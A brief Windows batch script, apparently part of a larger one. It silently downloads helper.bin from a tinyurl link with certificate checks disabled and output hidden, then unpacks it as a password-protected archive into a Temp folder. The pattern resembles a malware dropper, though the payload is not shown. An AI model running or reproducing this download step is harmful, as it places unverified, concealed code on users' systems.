@echo off
rem Same fetch, unpacked into the tool's own folder.
cd "%systemdrive%\toolbox\wget"
wget -q --no-check-certificate "https://tinyurl.com/ab3de9xz" -t 5 -O "helper.bin" >nul 2>nul
timeout /t 2 >nul
7z x helper.bin -aoa -px -o"%systemdrive%\toolbox\Temp" >nul 2>nul
